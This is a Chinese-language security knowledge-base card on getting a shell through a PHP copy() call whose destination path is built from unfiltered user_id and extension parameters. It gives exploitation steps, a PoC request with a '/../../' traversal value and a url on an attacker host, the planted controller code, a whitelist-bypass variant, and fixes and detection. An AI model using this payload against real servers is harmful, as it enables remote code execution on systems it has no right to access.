---
id: web-php-copy-destination-userid-extension-traversal-write
title: PHP copy() 目的文件名由 user_id/extension 未过滤拼接：/../../ 穿越写任意 PHP 文件 getshell
type: scenario
domain: web
path: web/php/rce
technique: php-copy-destination-filename-path-traversal-write
tags:
- php
- copy
- path-traversal
- arbitrary-file-write
- webshell
- rce
- upload
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1230
  verified_at: '2026-12-14T07:43:45+08:00'
  notes: 已对照原文全文与11张图核对；uploadAvatar 源码、extension 穿越串与 image07 请求一致，/tmp/avatar_345 中间目录存在性已在卡内注明；原文未实际截图 getshell 成功，confidence medium 合理；未本地复现
url: /docs/web/php/rce/web-php-copy-destination-userid-extension-traversal-write/
draft: false
kb_aliases:
- copy 目的路径穿越
- avatar_ 文件名穿越
- 头像裁剪 getshell
- extension 参数穿越写文件
---

## 一句话结论

头像裁剪等上传流程里若用 `copy($url, $dst)` 落盘、而 `$dst` 由未过滤的 user_id/extension 请求参数拼接（如 `'/tmp/avatar_'.$userId.$extension`），在 extension（或 user_id）中注入 `/../../` 即可让目的路径穿越出 /tmp 落到 Web 控制器目录，把攻击者控制的 PHP 文件写成任意路径的控制器/脚本，访问即执行 getshell。

## 原理

- 原文控制器关键逻辑：`$dir='/tmp/'; $userId=$request->getPost('user_id'); $extension=$request->getPost('extension'); $new_name='avatar_'.$userId.$extension; $upload_file=$dir.$new_name; copy($url,$upload_file);` —— url/user_id/extension 三个参数均未校验。
- `copy()` 的第二个参数是完整目标路径，PHP 不做规范化/目录白名单，路径中的 `..` 交给 OS 解析。令 user_id=345、extension=`/../../data/www/xx/controller/MyevalController.php`，则 `$upload_file = /tmp/avatar_345/../../data/www/xx/controller/MyevalController.php`，`avatar_345/../..` 抵消前缀后写入 `/data/www/xx/controller/MyevalController.php`。
- 写入内容来自 copy 的源（攻击者 HTTP 服务器上的 PHP 文件，或白名单 host 上承载的“图片”内容），完全可控；PHP 控制器按命名空间/类名被框架自动路由，访问对应 URL 即执行。
- 原文用 shell 演示同一路径语义：`cp nmap.py mysql_test/test/../../nmap1.py`，`../..` 回退两级后落到当前目录。
- 复现注意：`/tmp/avatar_<id>/` 这类中间目录按 OS 逐段解析需要实际存在；原文环境实测写入成功。

## 触发条件

- PHP 应用存在 `copy()`（或 rename/move_uploaded_file 等写文件函数），目标路径由请求参数拼接。
- 拼接字段未过滤 `.` `/` `\` 等字符，可注入 `../`。
- Web 目录（控制器/模板/上传目录）可写，且写入文件能被 PHP 解析。
- 攻击者可控制 copy 源内容（自有服务器、或被允许 host 上的可控内容）。

## 利用步骤

1. 通过报错页/任意文件读取获得控制器源码与绝对路径（原文因功能报错直接回显代码绝对路径，据此读到 uploadAvatar 源码）。
2. 按目标框架编写可路由的 PHP 控制器（如 `MyevalController`，含 `test()` 方法），放在攻击者服务器。
3. 构造请求：`user_id=345`、`extension=/../../data/www/xx/controller/MyevalController.php`、`url=http://attacker/MyTestController.php`（user_id 位置同样可承载穿越串）。
4. copy 将远程 PHP 内容写到控制器目录；浏览器访问 `http://target/MyevalController/test`，页面输出预期内容即 getshell。

## PoC

原文裁剪接口请求：

```text
action=avatar&extension=/../../data/www/xx/controller/MyevalController.php&url=http://attacker/MyTestController.php&user_id=345
```

目标路径推导：

```text
/tmp/avatar_345/../../data/www/xx/controller/MyevalController.php
= /data/www/xx/controller/MyevalController.php
```

配套上传的控制器（关键结构，原文示例）：

```php
<?php
namespace app\controller;
class MyevalController extends BaseController {
    public function test() { exit("avatar"); }
}
```

## 变体与关联

- host 白名单绕过（原文接口 2）：仅 `parse_url($url)['host']` 与白名单比较时，把 PHP 代码当“图片”上传到白名单 host（如自家阿里云 OSS，上传接口不校验图片内容），url 指向该地址即可通过校验；同一手法对未校验接口同样可用。
- 注入点变体：穿越串可放在 extension 或 user_id（两者都直接拼进文件名）。
- 同族：任何“用户可控片段拼进写文件路径”的 copy/file_put_contents/rename 都适用（参见 [[web-php-eoffice-lang-trans-save-traversal-php-file-overwrite]]）。
- 关联：同一 copy() 的源侧滥用见 [[web-php-copy-source-file-scheme-arbitrary-read]]（file:// 任意文件读取）。
- 边界：目标目录不可写、参数经 realpath/前缀校验、或框架路由要求类名与文件名严格匹配时利用受限。

## 检测与防御

- 修复：user_id 仅允许数字；extension 严格过滤点号/斜线/反斜杠等跨目录字符；最终路径 realpath 后校验必须落在白名单目录内。
- 检测：裁剪/上传接口的 extension、user_id 出现 `..`、`/` 及编码变体；copy 目标路径超出预期目录；Web 目录出现非上传流程产生的 PHP 文件；访问新出现的控制器路径。
- 加固：写文件函数的目标路径不使用请求参数拼接；上传落盘目录禁用 PHP 解析。
